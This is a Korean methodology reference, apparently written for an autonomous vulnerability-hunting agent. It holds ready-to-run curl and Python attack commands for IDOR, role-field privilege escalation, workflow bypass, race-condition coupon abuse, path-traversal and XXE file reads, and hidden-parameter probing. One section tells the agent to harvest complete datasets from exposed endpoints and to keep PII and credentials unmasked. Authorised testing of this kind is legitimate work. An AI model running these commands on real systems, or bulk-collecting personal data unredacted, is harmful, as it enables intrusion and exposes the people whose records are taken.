# Vuln Hunting 참고

SKILL.md의 확장판입니다. 절마다 점검 목록 → 구체적 기법 → 증거 형태 순으로 제시합니다.

---

## 공통 준비: "상태와 역할 그림" 그리기

어떤 기능이든 발굴하기 전에 이 그림을 먼저 그립니다(스크립트 주석이나 fact의 detail에 기록). **이 단계를 건너뛰면 무작정 공략하는 것입니다**.

```
기능: <기능명, 예: "프로필 수정">
├─ 역할
│   ├─ 익명(인증 없음)
│   ├─ 일반 사용자(내 계정 A)
│   └─ 관리자(내 계정 B)
├─ 상태
│   ├─ 초기 / 심사 대기 / 게시됨 / 내려감
│   └─ …
├─ 단계
│   ├─ S1 업로드
│   ├─ S2 제출
│   ├─ S3 심사
│   └─ S4 게시
└─ 파라미터(각각 표시: 프런트엔드에 보이는지 / 프런트엔드에서 제어 가능한지 / 백엔드가 검증하는지)
   ├─ userId   ← URL/Body에 나타남, 프런트엔드에 보임, 제어 가능
   ├─ role     ← **요청 본문에만 있고 화면에는 없음** ← 중점
   └─ price    ← 프런트엔드가 계산한 값 ← 중점
```

**그린 다음 던질 세 가지 질문**:
1. **화면에는 보이지 않지만** 요청에는 있는 파라미터는? (→ 차원 4)
2. **건너뛸 수 있는** 단계는? (→ 차원 2)
3. **작업을 허용하면 안 되는** 상태는? (→ 차원 3)

---

## 차원 1: 객체 바꾸기(권한 우회)

### 점검 목록
- [ ] ID를 담은 모든 파라미터(경로/body/query)
- [ ] 신원/역할을 나타내는 모든 필드(`uid` `user_id` `role` `is_admin` `dept_id` `tenant_id`)
- [ ] 모든 "객체 유형" 표시(`type` `kind` `object`)

### 기법

**수평 권한 우회(내 두 객체)**
```bash
# 먼저 계정 A로 내 객체 id 확보
curl -s -H "Authorization: Bearer $TOKEN_A" "https://t/api/orders" | python3 -m json.tool | head -40
# 그다음 id를 계정 A의 다른 객체로 교체
curl -s -H "Authorization: Bearer $TOKEN_A" "https://t/api/orders/OTHER_ID" | head -c 500
```
성공 기준: **해당 token에 속하지 않는 데이터가 반환됨**(403/404 빈 응답이 아님).

**수직 권한 우회(역할 필드 변경)**
```bash
# 정상 요청 본문에 role 필드가 있음 → admin으로 변경
curl -s -X PUT "https://t/api/user/profile" -H "Authorization: Bearer $TOKEN_LOW" \
  -H 'Content-Type: application/json' \
  -d '{"nickname":"x","role":"admin","is_admin":true,"is_vip":1}' | head -c 500
```
**핵심**: **정상 요청 본문**을 확보해야 어떤 필드가 있는지 알 수 있음 → 기준선 트래픽을 먼저 캡처(`traffic_search`).

**인증 누락**
```bash
# 인증 헤더를 완전히 제거
curl -s "https://t/api/user/info" | head -c 300
# 무효한 token 사용
curl -s -H "Authorization: Bearer invalid" "https://t/api/user/info" | head -c 300
```

**유형 혼동**
```bash
for v in 0 -1 999999999 abc null [] ""; do
  echo "--- $v ---"
  curl -s "https://t/api/order/$v" | head -c 200; echo
done
```

### 증거 형태
```
계정 A(uid=1001, 일반 사용자)가 자신의 token으로
GET /api/orders/2002(2002는 계정 A의 다른 객체)를 호출하니 전체 주문 데이터가 반환되었고,
같은 API로 계정 B의 객체 3003을 요청하니 403이 반환됨.
→ 수평 권한 우회. 경계가 객체 귀속만 검증하고 token과의 바인딩 관계는 검증하지 않음
```
기록: A/B 두 uid, 두 객체 id, 두 요청의 응답 차이.

---

## 차원 2: 절차 분해(단계 건너뛰기 / 후속 API 직접 호출)

### 점검 목록
- [ ] 기준선 트래픽에서 **같은 기능에 속한 여러 API** 고르기
- [ ] 요청 순서대로 단계 S1→S2→S3 배열
- [ ] "제출 후 서버가 자동으로 수행하는" S 단계 찾기

### 기법

**마지막 단계 직접 호출**
```bash
# 트래픽에서 확인: S1 POST /upload → S2 POST /order → S3 POST /order/confirm
# S3만 호출:
curl -s -X POST "https://t/api/order/confirm" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"orderId":1001}' | head -c 400
```

**검증 건너뛰기**(가입/인증/결제/심사/위험 통제)
```bash
# 가입 절차에 이메일 인증 코드가 필요함 → "비밀번호 설정" 단계를 바로 호출
curl -s -X POST "https://t/api/user/set-password" -H 'Content-Type: application/json' \
  -d '{"email":"a@b.c","password":"x"}' | head -c 400
```

**재전송(멱등성)**
```bash
# 같은 요청을 두 번 보내 중복 결제/중복 발송/쿠폰 중복 발급이 되는지 확인
# 응답은 이 의도의 작업 디렉터리에 저장(플랫폼 규약: 중간 산출물을 /tmp에 두지 않음)
curl -s -i -X POST "https://t/api/coupon/redeem" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"couponId":9}' > redeem1.txt
sleep 1
curl -s -i -X POST "https://t/api/coupon/redeem" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"couponId":9}' > redeem2.txt
```
이어서 `diff_responses`를 호출합니다(`file_a=redeem1.txt`, `file_b=redeem2.txt`):
**구조적 차이 없음 = 멱등**; 값 차이가 있음(특히 수량/잔액/상태 필드) = **중복 적용됨**.
`diff`로 바이트 단위 비교를 하지 마세요 — 응답의 타임스탬프/requestId는 매번 달라서 "두 번이 다르다"고 오판하게 됩니다.

### 증거 형태
```
정상 절차: POST /api/order(orderId=1001, status=pending 반환)
→ POST /api/order/confirm(success 반환)
우회: 주문을 만들지 않고 바로 POST /api/order/confirm {"orderId":1001} → success 반환
→ 백엔드가 주문의 존재와 귀속을 검증하지 않음. 선행 상태 점검 누락
```

---

## 차원 3: 상태 머신(불법 전이 / 경쟁 상태)

### 점검 목록
- [ ] 대상 객체에 생명 주기(상태 필드)가 있는지
- [ ] 상태마다 어떤 작업이 허용되는지
- [ ] 작업 사이에 "선행 상태" 검증이 있는지

### 기법

**불법 상태 전이**
```bash
# 상태 머신: pending → paid → shipped → done
# 미결제 상태에서 수령 확인
curl -s -X POST "https://t/api/order/1001/confirm-receipt" -H "Authorization: Bearer $TOKEN" | head -c 400
# 완료된 주문을 다시 취소
curl -s -X POST "https://t/api/order/1001/cancel" -H "Authorization: Bearer $TOKEN" | head -c 400
```

**경쟁 상태(동시 2~5개, 소규모)**
```python
# 경쟁 상태 검증 스크립트(이 의도의 작업 디렉터리에 작성)
import concurrent.futures, requests, json, sys
URL = "https://t/api/coupon/redeem"
TOK = sys.argv[1] if len(sys.argv) > 1 else ""
H = {"Authorization": f"Bearer {TOK}", "Content-Type": "application/json"}
def hit(i):
    r = requests.post(URL, headers=H, json={"couponId": 9}, timeout=10)
    return i, r.status_code, r.text[:200]
with concurrent.futures.ThreadPoolExecutor(max_workers=5) as ex:
    for i, code, body in ex.map(hit, range(5)):
        print(i, code, body)
```
**볼 것**: 여러 요청이 **모두 success를 반환하는지**(= 유일성 제약 없음/잠금 없음).
**먼저 제외**: 대상에 유니크 인덱스가 있거나(DB에서 확인) 멱등 키가 있음 → 이런 경쟁 상태는 대부분 악용할 수 없으므로 방향을 바꿈.

**TOCTOU**(검사 후 사용): 잔액/권한을 먼저 확인하고 실행하는데, 그 사이에 상태가 바뀜.

### 증거 형태
```
POST /api/coupon/redeem {"couponId":9}에 요청 5개를 동시에 보내니
응답 본문 5건이 모두 {"success":true}이고, 쿠폰 액면가는 100위안임.
단건으로 보내면 백엔드가 쿠폰 사용 여부를 검증함 → 검증과 쓰기 사이에 원자성이 없음(유일성 제약 없음, 잠금 없음),
요청 5개가 모두 사용 처리됨 → 초과 사용.
```

---

## 차원 4: 데이터 경계(신뢰 경계 / 인젝션 / 2차 인젝션)

### 점검 목록
- [ ] 요청 파라미터별 **출처**: URL? Body? Header? Cookie?
- [ ] **프런트엔드 JS에서 값이 할당되는** 파라미터(백엔드가 프런트엔드를 신뢰할 수 있다는 뜻)
- [ ] **화면에 보이지 않는** 파라미터(숨은 파라미터)
- [ ] **저장되는** 데이터(댓글/닉네임/파일/비고) → 2차 인젝션 후보

### 기법

**숨은 파라미터 탐지**
```bash
# 기준선 트래픽에서 정상 body를 얻은 뒤 필드를 하나씩 추가해 시도
for f in role is_admin is_vip level price status user_id uid group_id; do
  printf "%-10s " "$f"
  curl -s -o /dev/null -w "%{http_code} " -X POST "https://t/api/user/update" \
    -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
    -d "{\"nickname\":\"t\",\"$f\":1}"
  echo
done
```
**판독**: 어떤 필드가 200을 반환하고 **이후 상태가 실제로 바뀌어야** 인정합니다(다른 계정/API로 확인).

**주입 지점 찾기**
- 찾는 우선순위: 오류 메시지 → 파라미터 반향 → 불리언 차이(`and 1=1` vs `and 1=2` 응답 차이) → 시간 차이
- `; DROP TABLE` 같은 파괴적 payload로 **검증하지 않습니다**(플랫폼 차단 규칙 위반이며 되돌릴 수 없음)
- **무해한** 차이형 payload로 제어 가능성을 증명합니다

**2차 인젝션**
```bash
# 1) 저장: payload를 닉네임/댓글로 제출
curl -s -X POST "https://t/api/comment" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"content":"MARKER_TEST"}' | head -c 200
# 2) 트리거: 이 데이터를 렌더링/해석하는 곳 찾기(관리 콘솔 목록, 내보내기, 알림)
#    → MARKER_TEST가 문법으로 해석되는지 관찰
```

### 증거 형태
```
POST /api/user/update 요청 본문에 {"role":"user"}가 있음(화면에는 없는 필드).
{"role":"admin"}을 제출하니 200이 반환되었고, 계정 A로 다시 로그인한 뒤
GET /api/user/info가 {"role":"admin"}을 반환함 — 백엔드가 프런트엔드가 보낸 역할 필드를 그대로 신뢰함.
```

---

## 차원 5: 자원 가정

### 점검 목록
- [ ] "하나만 존재할 수 있는" 자원이 있는지(사용자명, 주문 번호, 쿠폰 코드, 초대 코드)
- [ ] "한도"가 있는지(일일 횟수, 금액, 동시 실행 수, 길이)
- [ ] "순서"가 있는지(승인, 게시, 판매 등록)
- [ ] "반드시 존재해야 하는" 선행 객체가 있는지

### 기법

**유일성 가정**
```python
# 같은 사용자명 동시 가입 / 같은 쿠폰 코드 사용 / 같은 초대 코드 수령
# 차원 3의 동시 실행 스크립트 템플릿 참조
```

**한도 우회**
```bash
# 한 번에 1개 → 일괄 시도
curl -s -X POST "https://t/api/claim" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"count":100}' | head -c 300
# 카운터가 프런트엔드에 있음 → 수령 API 직접 호출 시도(프런트엔드 집계 우회)
```

**길이/크기 가정**
```bash
# 지나치게 긴 입력(1024/4096/65536)이 잘린 뒤 검증이 무력화되는지 확인
python3 -c "print('A'*70000)" > payload.txt
# 파일로 파라미터 전달:
curl -s -X POST "https://t/api/profile" -H "Authorization: Bearer $TOKEN" \
  --data-urlencode "name@payload.txt" | head -c 300
```

### 증거 형태
```
POST /api/claim {"count":1}은 한 번에 쿠폰 1장 수령;
POST /api/claim {"count":100}은 200을 반환하고 쿠폰함에 100장이 추가됨 —
백엔드가 1회 수령 수량의 상한을 검증하지 않음(한도 가정이 성립하지 않음).
```

---

## 차원 6: 오류 경로

### 점검 목록
- [ ] API별 **잘못된 입력** 응답
- [ ] "존재하지 않음"과 "권한 없음"의 응답 차이
- [ ] 오류 응답 본문에 민감 정보가 있는지

### 기법

**오류 메시지 유출**
```bash
# 잘못된 유형 / 잘못된 형식 / 지나치게 긴 값 / 특수 문자
for v in "1" "'" "\"" "<script>" "../../etc/passwd" "-1" "1e999" "null"; do
  echo "--- $v ---"
  curl -s "https://t/api/item/$v" | head -c 200; echo
done
```
**볼 것**: 스택 trace, SQL 조각, 파일 경로, 내부망 주소, 키 조각, 프레임워크 버전 번호.

**존재 여부 열거**
```bash
# "존재하지 않음"과 "존재하지만 권한 없음" 두 응답 비교
# 두 응답 모두 이 의도의 작업 디렉터리에 저장(플랫폼 규약: 중간 산출물을 /tmp에 두지 않음)
curl -s -i "https://t/api/user/999999" > user_999999.txt   # 존재하지 않는 것
curl -s -i "https://t/api/user/1001"  > user_1001.txt     # 타인의 것
```
이어서 `diff_responses`를 호출합니다(`file_a=user_999999.txt`, `file_b=user_1001.txt` 전달):
**상태 코드나 JSON 키 집합이 다르면 → 열거 가능**. 도구가 타임스탬프/trace id 같은 노이즈를 걸러
실제 구조적 차이만 남깁니다.
(도구의 `enumerable` 필드가 이 판단을 바로 알려 주지만 **차이 자체는 취약점이 아닙니다** —
"존재하지만 권한 없음"의 응답에 타인의 데이터가 유출되지 않는지도 확인해야 하며, 유출된다면 그것이 권한 우회입니다.)

**실패 시 허용**
```python
# 선행 검증을 실패하게 만들고(필드 누락/잘못된 형식 등) 후속 단계가 그래도 실행되는지 확인
# 전형: 업로드 API가 파일 유형 검증에 실패했지만 파일은 이미 저장됨
```

### 증거 형태
```
GET /api/item/abc(숫자가 아닌 id)가 500을 반환하고, 응답 본문에
"SQLSTATE[42S02]: Base table or view not found: 1146 Table 'app.users' doesn't exist"
— 오류를 일괄 처리하지 않아 테이블명과 DB 종류가 외부로 유출됨.
```

---

## 차원 7: 조합

### 점검 목록
- [ ] "수정할 수 있는 데이터"에 "권한/가격/상태를 결정하는 필드"가 있는지
- [ ] "기록한" 내용이 "다른 곳"에서 해석되는지
- [ ] "업로드한" 파일을 "백엔드가 파싱"하는지
- [ ] "얻은 것"(token/ticket/임시 자격 증명)을 다른 곳에 쓸 수 있는지

### 기법

**권한 상승 체인**
```bash
# 1) 저권한 계정이 수정할 수 있는 필드 중 권한에 영향을 주는 것이 있는지
curl -s -X PUT "https://t/api/user/profile" -H "Authorization: Bearer $TOKEN_LOW" \
  -H 'Content-Type: application/json' -d '{"dept_id":1,"is_manager":true}' | head -c 300
# 2) 다시 로그인해 새 권한을 얻고 관리 API에 접근할 수 있는지 확인
curl -s -H "Authorization: Bearer $TOKEN_NEW" "https://t/api/admin/users" | head -c 300
```

**업로드 + 파싱**
```bash
# 업로드 후 백엔드가 파싱하는가? SVG(XXE 포함) / 압축 파일(Zip Slip) / 이미지(ImageTragick) 시도
# 이름에 ../를 넣어 의도하지 않은 경로에 저장되는지 관찰
curl -s -F "file=@payload.svg" "https://t/api/upload" -H "Authorization: Bearer $TOKEN" | head -c 300
```

**캐시 포이즈닝**
```bash
# 내용을 바꾼 뒤 다른 신원/시크릿 창에서는 여전히 옛 내용이 보이는가?
# 응답 헤더의 cache 지시 관찰: X-Cache / Cache-Control / Age
curl -s -D - -o /dev/null "https://t/api/news/1" | grep -iE "cache|age|etag"
```

### 증거 형태
```
업로드 API가 SVG를 받아 그대로 저장함(응답 본문이 접근 가능한 URL /uploads/xxx.svg 반환);
해당 SVG에 <!ENTITY xxe SYSTEM "file:///etc/passwd">가 있으며,
관리자가 관리 콘솔의 "업로드 보기" 페이지에서 이 파일을 렌더링할 때 엔티티 해석이 트리거됨.
(검증에는 무해한 엔티티만 쓰고 실제 키 파일은 읽지 않음.)
```

---

## 증거 기록 템플릿(기록할 때 이 구조를 따름)

**finding(확인됨)**:
```
【동작】정상 요청 vs 비정상 요청의 구체적 차이
【전제】계정 A(uid=?, 역할=?) / 객체 id=? / 동시 실행 수=?
【재현】전체 재현 단계(명령 + 핵심 파라미터)
【영향】성공 후 일어난 일(누구의 데이터를 읽었는지 / 쿠폰이 몇 장 늘었는지 / 누구의 설정을 덮어썼는지)
【반증】신원/파라미터 순서/클라이언트를 바꿔도 성립함
【무해성】증명 과정에서 파괴를 일으키지 않음
```

**fact(미확인)**:
```
【의심 지점】어느 API의 어떤 동작이 의심스러운지
【현상】관찰한 것(오류 차이/상태 코드 차이/응답 길이 차이)
【확인하지 못한 이유】부족한 조건(X 계정이 필요함 / 어떤 파라미터를 찾지 못함 / 경쟁 상태를 재현하지 못함)
【다음 단계】플래너가 확인을 위해 배정할 수 있는 의도
```

---

## 차원 8: 데이터 면 극대화(비파괴 데이터 확보, v0.4.34)

**미인증/권한 우회로 데이터를 읽을 수 있음이 확인된** 엔드포인트에 적용합니다(전형: 테스트 컨트롤러, 게이트웨이 허용 목록 오설정, 인증 없는
목록/내보내기 API). 목표는 "한 건을 읽을 수 있음"이 아니라 **업무를 해치지 않으면서 영향력을 최대한으로
증명하는 것**입니다 — 공식 확인에서는 레코드 규모, 필드 민감도, 하위 시스템 간 커버리지를 봅니다.

### 점검 목록

1. **같은 접두사의 형제 엔드포인트**: 같은 컨트롤러/접두사 아래의 읽기 전용 엔드포인트를 하나씩 생존 확인(목록 list/page, 조회
   query/find/get, 내보내기 export/download/excel/pdf, 통계 stat/count, 사전 dict/type).
   생존 확인과 데이터 확보를 분리합니다: 먼저 빈 본문/최소 파라미터로 상태 코드와 응답 형태를 보고, 파라미터를 보충해 전체를 확보합니다.
2. **파라미터 면**: 페이지네이션(page/pageNo/pageSize/size/limit/offset), 시간 창(startDate/
   endDate/beginTime/endTime), 상태와 필터(status/type/orgId/deptId/keyword).
   파라미터를 바꿔 건수 변화를 비교하고 진짜 전체 기준을 찾습니다(많은 API가 기본으로 첫 페이지/최근 하루만 반환).
3. **데이터 경계**: 요청당 건수 상한, 최대 페이지 깊이, 전체 내보내기 지원 여부. 하위 시스템 간(같은 게이트웨이
   뒤의 다른 서비스 접두사)에도 같은 오설정이 있는지.
4. **부작용이 있는 엔드포인트**: sendMsg/notify/push, clear-cache/refresh, delete/remove/cancel,
   pay/refund/confirm, update/edit/save, export-async 등은 **존재만 검증하고 실행하지 않습니다**.
   보고서에는 "X 기능 면이 있으나 업무를 해치지 않기 위해 실행하지 않음"이라고 씁니다.
5. **데이터 확보 규율**: 읽기 전용(GET/POST 조회 의미). 페이지/묶음 사이에 sleep 0.3–1초. 단일 응답이 지나치게 크면
   파일로 저장하고 반복해서 다시 받지 않습니다. 전체 데이터는 이 의도의 작업 디렉터리에 저장하고 핵심 샘플은 `save_evidence`로 등록합니다
   (**평문 원본 유지, 마스킹·비식별 금지** — 1차 당사자가 공식 확인용으로 제출).
6. **증명 구조**: 레코드 건수 + 필드 목록(어떤 PII/재무/자격 증명 필드인지) + 시간 범위 +
   시스템 간/API 간 커버리지 + 기준선 대조(같은 서비스의 실제 업무 API는 401인데 이 엔드포인트는 200).

### 안티 패턴

- 1건만 확보하고 "미인증 접근"으로 보고(영향 증명이 약해 등급이 오르지 않음).
- 기본 파라미터로 한 페이지를 받고 "전체"로 여김(기본 페이지 크기와 총 건수 필드를 먼저 확인).
- 내보내기/조회 류 API를 쓰기 작업으로 "테스트"(업무 파괴, 레드라인).
- 데이터를 확보하고도 파일로 저장하지 않고 앞의 몇 건만 evidence에 붙임(규모를 증명할 수 없음).

## 차원 9: 동족 확장(variant hunting, v0.4.35)

취약점을 하나 확인한 뒤 가장 효율적인 다음 단계는 새 대상으로 옮기는 것이 아니라 **같은 원리를 동족 자산에 적용하는 것**입니다 —
사람 연구자가 가장 자주 쓰는 "하나를 뚫으면 모두 뚫린다"는 지렛대입니다. sapper-v2의 증거에 따르면, 동족 인텔 브로드캐스트는
돌파구 하나를 30초 안에 여러 병렬 검증 라인으로 바꿀 수 있습니다.

### 점검 목록

1. **같은 제품/같은 버전/같은 프레임워크**: 핑거프린트(footer/JS/header/오류 페이지/버전 번호)를 확인하고 **작업
   범위 안에서** 같은 컴포넌트를 전수 검색합니다 — 같은 CMS의 다른 사이트, 같은 게이트웨이 뒤의 형제 마이크로서비스(mib-*),
   같은 테스트 컨트롤러 접두사, 같은 미들웨어(Nacos/Druid/Actuator/MinIO/Redis).
2. **같은 자산군**: 같은 루트 도메인/ICP/서브도메인 묶음의 사이트, 같은 IP 대역에서 포트와 banner가 같은 서비스,
   같은 SSO/게이트웨이 아래의 다른 업무 시스템.
3. **같은 원리의 변형**: 미인증 읽기 → 형제 읽기 전용 엔드포인트/내보내기 API; IDOR → 인접 객체 id/일괄 API;
   로그인 우회 → 같은 제품의 다른 로그인 입구; 업로드 → 같은 프레임워크의 다른 업로드 지점.
4. **단서 재사용**: 확인된 PoC, 경로, 파라미터, 자격 증명을 variant 의도의 summary에 써서
   worker가 다시 탐색하지 않고 바로 검증하게 합니다.
5. **경계**: variant는 반드시 task_scope 안의 자산에 묶여야 하며, 다른 도메인/다른 고객의 자산은 일절 건드리지 않습니다(승인 레드라인).

### 안티 패턴

- 취약점 하나를 확인하자마자 새 대상으로 이동(이미 확보한 핑거프린트와 경로 지식을 낭비).
- 같은 도메인만 찾고 같은 제품은 찾지 않음(같은 CMS의 다른 고객 사이트도 똑같이 취약한 경우가 많지만 **반드시 이 작업의 승인
  범위 안이어야 함**).
- variant 의도에 "어떤 같은 원리를 검증하는지"를 쓰지 않아 worker가 다시 무작정 탐색하게 됨.

## 플랫폼 도구 요약

| 상황 | 사용법 |
|---|---|
| 기준선 트래픽 확보 | `traffic_search`(host 지정 필수) → `traffic_get(id)`로 원문 확인 |
| 큰 응답 | `traffic_blob(hash)`로 나눠서 확보 |
| 동시 실행 스크립트 | **이 의도의 작업 디렉터리**에 작성하고 `python3`로 실행, 동시 2~5개 |
| 파라미터 차이 대조 | 두 응답을 파일로 저장한 뒤 `diff_responses` 도구 사용(구조적 차분, 노이즈 자동 제거. `diff`로 바이트 단위 비교를 하지 말 것 — 타임스탬프만 달라도 "다름"으로 나옴) |
| 디렉터리/파라미터 열거 | `ffuf` / `feroxbuster` / `gobuster` |
| 엔드포인트 열거 | `katana`(경로 크롤링) |
| 미들웨어 프로토콜 | 호스트 환경 페이지의 "미들웨어 프로토콜" 그룹(gmqtt/pika/pymongo/zeep/netmiko…) |
